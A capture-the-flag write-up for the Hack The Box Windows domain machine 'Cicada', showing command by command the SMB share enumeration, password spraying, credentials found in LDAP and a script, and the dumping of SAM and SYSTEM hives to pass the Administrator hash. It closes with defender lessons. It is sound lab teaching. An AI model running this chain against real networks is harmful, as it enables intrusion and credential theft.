---
aliases: ["/writeups/htb-cicada/"]
title: "HTB — Cicada"
date: 2026-11-19
side: "red"
summary: "A default password in an HR share and a password left in an LDAP description chain through three users into a Backup Operators account, then SeBackupPrivilege dumps the SAM and SYSTEM hives for the local Administrator hash."
tags: ["htb-machine", "active-directory", "password-spray", "sebackupprivilege", "ldap", "smb"]
---
**Box:** Cicada &nbsp;·&nbsp; **OS:** Windows (AD / `cicada.htb`) &nbsp;·&nbsp; **Difficulty:** Easy &nbsp;·&nbsp; **IP:** 10.129.231.149

{{< figure src="solved.png" alt="HTB solved badge for Cicada" class="solved-badge" >}}

Cicada is a pure-AD credential-hopping box: a default password posted to an HR share, a second password sitting in an LDAP `description`, a third hard-coded in a backup script, and finally a `Backup Operators` membership that turns `SeBackupPrivilege` into a full SAM dump. No exploits — just enumeration and the habit of reading every field.

## Recon

```bash
sudo nmap -sV -sC 10.129.231.149
```

A Server 2022 domain controller for `cicada.htb` with WinRM (5985) exposed. SMB signing is required.

## Enumeration — HR share → default password

Guest/null can enumerate shares, and two non-default ones stand out — `DEV` and `HR`:

```bash
nxc smb cicada.htb -u '.' -p '' --shares
# HR    READ
# DEV
```

`HR` is readable and holds an onboarding notice with the company default password:

```bash
smbclient -N //10.129.231.149/HR -c 'get "Notice from HR.txt"'
```

```text
Your default password is: Cicada$M6Corpb*@Lp#nZp!8
```

Build a user list by RID-brute, then spray the default password across it:

```bash
netexec smb CICADA-DC -u guest -p '' --rid-brute | grep SidTypeUser \
  | cut -d'\' -f2 | cut -d' ' -f1 | tee users
netexec smb CICADA-DC -u users -p 'Cicada$M6Corpb*@Lp#nZp!8' --continue-on-success
# [+] cicada.htb\michael.wrightson:Cicada$M6Corpb*@Lp#nZp!8
```

## michael.wrightson → david.orelious (password in LDAP description)

`michael.wrightson` has no WinRM, but authenticated LDAP enumeration dumps every user's `description` — and one of them is a password:

```bash
netexec ldap CICADA-DC -u michael.wrightson -p 'Cicada$M6Corpb*@Lp#nZp!8' --users
```

```text
david.orelious  ...  Just in case I forget my password is aRt$Lp#7t*VQ!3
```

## david.orelious → emily.oscars (password in backup script)

`david.orelious` has no WinRM either, but unlike the others he can read the `DEV` share:

{{< figure src="01-dev-share.png" alt="Confirming david.orelious has read access to the DEV share" caption="david.orelious is the one user who can read the DEV share." >}}

```bash
smbclient //CICADA-DC/DEV -U 'david.orelious%aRt$Lp#7t*VQ!3' -c 'get Backup_script.ps1'
strings Backup_script.ps1
```

```powershell
$username = "emily.oscars"
$password = ConvertTo-SecureString "Q!3@Lp#M6b*7t*Vt" -AsPlainText -Force
```

`emily.oscars` **can** use WinRM — that's the shell and the user flag:

```bash
netexec winrm CICADA-DC -u emily.oscars -p 'Q!3@Lp#M6b*7t*Vt'
# [+] cicada.htb\emily.oscars:Q!3@Lp#M6b*7t*Vt (Pwn3d!)
evil-winrm -i cicada.htb -u emily.oscars -p 'Q!3@Lp#M6b*7t*Vt'
*Evil-WinRM* PS ...\Desktop> cat user.txt
# 90310***************************
```

## Privilege escalation — SeBackupPrivilege

`emily.oscars` is a member of **Backup Operators**:

```text
*Evil-WinRM* PS ...> whoami /priv
SeBackupPrivilege   Back up files and directories   Enabled
SeRestorePrivilege  Restore files and directories   Enabled
```

Backup Operators can read any file on the DC, which includes the registry hives. Save the SAM and SYSTEM hives, pull them down, and extract the local Administrator hash offline:

```bash
reg save hklm\sam sam
reg save hklm\system system
download sam
download system
```

Dump the hives offline to recover the local Administrator hash, then pass-the-hash for a shell as Administrator and the root flag:

```bash
impacket-secretsdump -sam sam -system system LOCAL
# Administrator:500:aad3b435b51404eeaad3b435b51404ee:2b87e7c93a3e8a0ea4a581937016f341:::
evil-winrm -i cicada.htb -u administrator -H 2b87e7c93a3e8a0ea4a581937016f341
*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
# c9ebc***************************
```

## What a defender should have caught

- **A default password handed out in a readable share.** The HR notice gives an attacker a password to spray against every account they can enumerate. Onboarding secrets don't belong in a guest-readable share, and a per-user temporary password (force-changed at first logon) beats one shared default.
- **Passwords in `description` and script files.** `david.orelious`'s password sat in an LDAP description; `emily.oscars`'s sat in a backup script on a share. Sweep AD `description`/`info` fields and file shares for credential patterns — both are five-minute audits that would have broken this chain.
- **Backup Operators on an ordinary user.** `SeBackupPrivilege` is read-any-file, including the registry hives that yield the local admin hash. Keep that membership off interactive accounts and reserve it for monitored backup identities.
- **No detection on hive access.** `reg save` of `hklm\sam`/`hklm\system` by a non-admin, followed by SMB download, is a loud sequence that file-system auditing and EDR should flag.
